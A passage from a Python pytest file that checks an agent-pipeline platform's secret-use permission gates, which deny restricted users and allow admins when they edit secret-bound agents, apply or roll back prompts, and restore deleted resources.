    assert stamp_mock.await_args.kwargs["resource_id"] == prim_id
    assert stamp_mock.await_args.kwargs["content"] == entry.content_json


@pytest.mark.asyncio
async def test_agent_row_clearing_nullable_delivery_fields_and_composite_binding_requires_secret_use(
    client: AsyncClient,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.agent import Agent
    from farna.db.models.composite_template import CompositeTemplate

    agent_id = uuid.uuid4()
    template_id = uuid.uuid4()
    template_node = {
        "id": "tpl-node",
        "node_type": "sandbox_agent",
        "agent_id": str(agent_id),
        "agent_commands": ["echo template-node"],
        "env_vars": {"API_KEY": "{{ secrets.API_KEY }}"},
    }
    async with maker() as session, session.begin():
        session.add(
            Agent(
                id=agent_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="Bound Agent",
                description="Bound agent description",
                prompt_template="old prompt",
                agent_commands=["echo agent-row"],
                kind="inline_llm",
                required_environment_capabilities=[],
                connector_type_refs=[],
                retry_policy={},
                prompt_version_history=[],
            )
        )
        session.add(
            CompositeTemplate(
                id=template_id,
                organisation_id=_ORG_ID,
                workspace_id=_WORKSPACE_ID,
                account_id=_ACCOUNT_ID,
                name="Bound template",
                sub_pipeline_graph_json={"nodes": [template_node], "edges": []},
                parameter_ports_json=[],
                version="1.0.0",
            )
        )
        session.add(
            SecretRefGrandfather(
                organisation_id=_ORG_ID,
                surface=SURFACE_COMPOSITE_TEMPLATE_NODE_ENV_VAR,
                resource_id=template_id,
                target="tpl-node:API_KEY",
                secret_key="API_KEY",
            )
        )
    _use_restricted()
    resp = await client.patch(
        f"/api/v1/agents/{agent_id}",
        json={"agent_commands": None, "required_environment_capabilities": [], "template_id": None},
    )
    assert resp.status_code == 403, resp.text
    assert "secret_use_required" in resp.text
    async with maker() as session:
        stored = await session.get(Agent, agent_id)
        assert stored is not None
        assert stored.agent_commands == ["echo agent-row"]

    _use_admin()
    allowed = await client.patch(
        f"/api/v1/agents/{agent_id}",
        json={"agent_commands": None, "required_environment_capabilities": [], "template_id": None},
    )
    assert allowed.status_code == 200, allowed.text


@pytest.mark.asyncio
async def test_agent_command_sync_gates_shared_agent_against_other_pipeline(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.core.secret_use import SURFACE_PIPELINE_NODE_ENV_VAR
    from farna.db.models.agent import Agent
    from farna.db.models.pipeline import Pipeline as PipelineRow

    agent_id = uuid.uuid4()
    other_pipeline_id = uuid.uuid4()
    other_node = {
        "id": "other-node",
        "node_type": "sandbox_agent",
        "agent_id": str(agent_id),
        "agent_commands": ["echo old"],
        "env_vars": {"API_KEY": "{{ secrets.API_KEY }}"},
    }
    async with maker() as session, session.begin():
        session.add(
            Agent(
                id=agent_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="Shared Agent",
                prompt_template="prompt",
                agent_commands=["echo old"],
                kind="inline_llm",
                required_environment_capabilities=[],
                connector_type_refs=[],
                retry_policy={},
                prompt_version_history=[],
            )
        )
        session.add(
            PipelineRow(
                id=other_pipeline_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="other-pipeline",
                graph_nodes_json=[other_node],
                visibility="org",
            )
        )
        session.add(
            SecretRefGrandfather(
                organisation_id=_ORG_ID,
                surface=SURFACE_PIPELINE_NODE_ENV_VAR,
                resource_id=other_pipeline_id,
                target="other-node:API_KEY",
                secret_key="API_KEY",
            )
        )

    node_a = {
        "id": _NODE_ID,
        "node_type": "sandbox_agent",
        "agent_id": str(agent_id),
        "agent_commands": ["echo mutating-node"],
        "env_vars": {},
        "position": {"x": 10.0, "y": 20.0},
        "label": "Node A",
        "template_id": "opencode",
        "mode": "llm",
        "agent_prompt": "Do the thing",
        "timeout_seconds": 900,
    }
    _use_restricted()
    denied = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [node_a], "edges": []})
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text
    async with maker() as session:
        stored = await session.get(Agent, agent_id)
        assert stored is not None
        assert stored.agent_commands == ["echo old"]

    _use_admin()
    allowed = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [node_a], "edges": []})
    assert allowed.status_code == 200, allowed.text
    async with maker() as session:
        stored = await session.get(Agent, agent_id)
        assert stored is not None
        assert stored.agent_commands == ["echo mutating-node"]


@pytest.mark.asyncio
async def test_agent_row_clearing_delivery_field_gates_pipeline_bound_agent(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.agent import Agent
    from farna.db.models.pipeline import Pipeline as PipelineRow

    agent_id = uuid.uuid4()
    node = {
        "id": _NODE_ID,
        "node_type": "sandbox_agent",
        "agent_id": str(agent_id),
        "agent_commands": ["echo node-level"],
        "env_vars": {"API_KEY": "{{ secrets.API_KEY }}"},
    }
    async with maker() as session, session.begin():
        session.add(
            Agent(
                id=agent_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="Pipeline Bound Agent",
                description="Pipeline bound description",
                prompt_template="old prompt",
                agent_commands=["echo agent-level"],
                kind="inline_llm",
                required_environment_capabilities=[],
                connector_type_refs=[],
                retry_policy={},
                prompt_version_history=[],
            )
        )
        row = await session.get(PipelineRow, pipeline)
        assert row is not None
        row.graph_nodes_json = [node]
        session.add(
            SecretRefGrandfather(
                organisation_id=_ORG_ID,
                surface=SURFACE_PIPELINE_NODE_ENV_VAR,
                resource_id=pipeline,
                target=f"{_NODE_ID}:API_KEY",
                secret_key="API_KEY",
            )
        )

    _use_restricted()
    denied = await client.patch(
        f"/api/v1/agents/{agent_id}",
        json={"agent_commands": None, "required_environment_capabilities": [], "template_id": None},
    )
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text

    _use_admin()
    allowed = await client.patch(
        f"/api/v1/agents/{agent_id}",
        json={"agent_commands": None, "required_environment_capabilities": [], "template_id": None},
    )
    assert allowed.status_code == 200, allowed.text


@pytest.mark.asyncio
async def test_restore_endpoints_require_secret_use_even_without_secret_references(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from datetime import UTC, datetime

    from farna.db.models.composite_template import CompositeTemplate
    from farna.db.models.environment_profile import EnvironmentProfile

    _use_admin()
    saved = await client.put(f"/api/v1/pipelines/{pipeline}/graph", json={"nodes": [], "edges": []})
    assert saved.status_code == 200, saved.text
    deleted_pipeline = await client.delete(f"/api/v1/pipelines/{pipeline}")
    assert deleted_pipeline.status_code in {200, 204}, deleted_pipeline.text

    created_lib = await client.post(
        "/api/v1/libraries",
        json={"primitive_type": "workflow", "name": "Plain Library", "slug": "plain-library", "content_json": {"agents": []}},
    )
    assert created_lib.status_code == 201, created_lib.text
    lib_id = created_lib.json()["id"]
    deleted_lib = await client.delete(f"/api/v1/libraries/{lib_id}")
    assert deleted_lib.status_code == 200, deleted_lib.text

    template_id = uuid.uuid4()
    profile_id = uuid.uuid4()
    async with maker() as session, session.begin():
        session.add(
            CompositeTemplate(
                id=template_id,
                organisation_id=_ORG_ID,
                workspace_id=_WORKSPACE_ID,
                account_id=_ACCOUNT_ID,
                name="Plain template",
                sub_pipeline_graph_json={"nodes": [_sandbox_node(env={})], "edges": []},
                parameter_ports_json=[],
                version="1.0.0",
                deleted_at=datetime(2026, 1, 1, tzinfo=UTC),
            )
        )
        session.add(
            EnvironmentProfile(
                id=profile_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="plain-profile",
                provider_type="e2b",
                capabilities_json=[],
                config_json={},
                secret_refs_json=[],
                persistence_policy="ephemeral",
                status="active",
                visibility="org",
                deleted_at=datetime(2026, 1, 1, tzinfo=UTC),
            )
        )

    _use_restricted()
    for path in (
        f"/api/v1/pipelines/{pipeline}/restore",
        f"/api/v1/libraries/{lib_id}/restore",
        f"/api/v1/composite-templates/{template_id}/restore",
        f"/api/v1/environment-profiles/{profile_id}/restore",
    ):
        denied = await client.post(path)
        assert denied.status_code == 403, (path, denied.text)
        assert "restore_requires_secret_use" in denied.text

    _use_admin()
    for path in (
        f"/api/v1/pipelines/{pipeline}/restore",
        f"/api/v1/libraries/{lib_id}/restore",
        f"/api/v1/composite-templates/{template_id}/restore",
        f"/api/v1/environment-profiles/{profile_id}/restore",
    ):
        allowed = await client.post(path)
        assert allowed.status_code == 200, (path, allowed.text)
    async with maker() as session:
        stamps = (await session.execute(select(SecretRefGrandfather))).scalars().all()
        assert not stamps


@pytest.mark.asyncio
async def test_restore_missing_environment_profile_returns_404(client: AsyncClient) -> None:
    _use_admin()
    missing = await client.post(f"/api/v1/environment-profiles/{uuid.uuid4()}/restore")
    assert missing.status_code == 404, missing.text


@pytest.mark.asyncio
async def test_agent_prompt_apply_and_rollback_require_secret_use_for_bound_delivery(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.agent import Agent
    from farna.db.models.pipeline import Pipeline as PipelineRow

    agent_id = uuid.uuid4()
    node = {
        "id": _NODE_ID,
        "node_type": "sandbox_agent",
        "agent_id": str(agent_id),
        "env_vars": {"API_KEY": "{{ secrets.API_KEY }}"},
    }
    async with maker() as session, session.begin():
        session.add(
            Agent(
                id=agent_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="Prompt Agent",
                description="Prompt agent description",
                prompt_template="current prompt",
                prompt_version_history=[
                    {
                        "version": "v1",
                        "template": "historical prompt",
                        "created_at": "2026-01-01T00:00:00+00:00",
                        "notes": "",
                        "optimized_from": None,
                        "check_result_ids": [],
                    }
                ],
                agent_commands=["echo agent"],
                kind="inline_llm",
                required_environment_capabilities=[],
                connector_type_refs=[],
                retry_policy={},
            )
        )
        row = await session.get(PipelineRow, pipeline)
        assert row is not None
        row.graph_nodes_json = [node]
        session.add(
            SecretRefGrandfather(
                organisation_id=_ORG_ID,
                surface=SURFACE_PIPELINE_NODE_ENV_VAR,
                resource_id=pipeline,
                target=f"{_NODE_ID}:API_KEY",
                secret_key="API_KEY",
            )
        )

    _use_restricted()
    apply_denied = await client.post(
        f"/api/v1/agents/{agent_id}/prompts/v1/apply",
        json={"suggested_prompt": "optimized prompt"},
    )
    assert apply_denied.status_code == 403, apply_denied.text
    assert "secret_use_required" in apply_denied.text
    rollback_denied = await client.put(f"/api/v1/agents/{agent_id}/prompts/rollback/v1")
    assert rollback_denied.status_code == 403, rollback_denied.text
    assert "secret_use_required" in rollback_denied.text
    async with maker() as session:
        stored = await session.get(Agent, agent_id)
        assert stored is not None
        assert stored.prompt_template == "current prompt"


@pytest.mark.asyncio
async def test_rollback_reserved_current_label_cannot_bypass_secret_use_gate(
    client: AsyncClient,
    pipeline: uuid.UUID,
    maker: async_sessionmaker[AsyncSession],
) -> None:
    from farna.db.models.agent import Agent
    from farna.db.models.pipeline import Pipeline as PipelineRow

    agent_id = uuid.uuid4()
    node = {
        "id": _NODE_ID,
        "node_type": "sandbox_agent",
        "agent_id": str(agent_id),
        "env_vars": {"API_KEY": "{{ secrets.API_KEY }}"},
    }
    async with maker() as session, session.begin():
        session.add(
            Agent(
                id=agent_id,
                organisation_id=_ORG_ID,
                account_id=_ACCOUNT_ID,
                name="Reserved Label Agent",
                description="Reserved label agent description",
                prompt_template="safe prompt",
                prompt_version_history=[
                    {
                        "version": "current",
                        "template": "target prompt",
                        "created_at": "2026-01-01T00:00:00+00:00",
                        "notes": "",
                        "optimized_from": None,
                        "check_result_ids": [],
                    }
                ],
                agent_commands=["echo agent"],
                kind="inline_llm",
                required_environment_capabilities=[],
                connector_type_refs=[],
                retry_policy={},
            )
        )
        row = await session.get(PipelineRow, pipeline)
        assert row is not None
        row.graph_nodes_json = [node]
        session.add(
            SecretRefGrandfather(
                organisation_id=_ORG_ID,
                surface=SURFACE_PIPELINE_NODE_ENV_VAR,
                resource_id=pipeline,
                target=f"{_NODE_ID}:API_KEY",
                secret_key="API_KEY",
            )
        )

    _use_restricted()
    denied = await client.put(f"/api/v1/agents/{agent_id}/prompts/rollback/current")
    assert denied.status_code == 403, denied.text
    assert "secret_use_required" in denied.text
    apply_denied = await client.post(
        f"/api/v1/agents/{agent_id}/prompts/current/apply",
        json={"suggested_prompt": "optimized prompt"},
    )
    assert apply_denied.status_code == 422, apply_denied.text

    _use_admin()
    reserved = await client.put(f"/api/v1/agents/{agent_id}/prompts/rollback/current")
    assert reserved.status_code == 403, reserved.text
    assert "reserved" in reserved.text
    async with maker() as session:
        stored = await session.get(Agent, agent_id)
        assert stored is not None
        assert stored.prompt_template == "safe prompt"
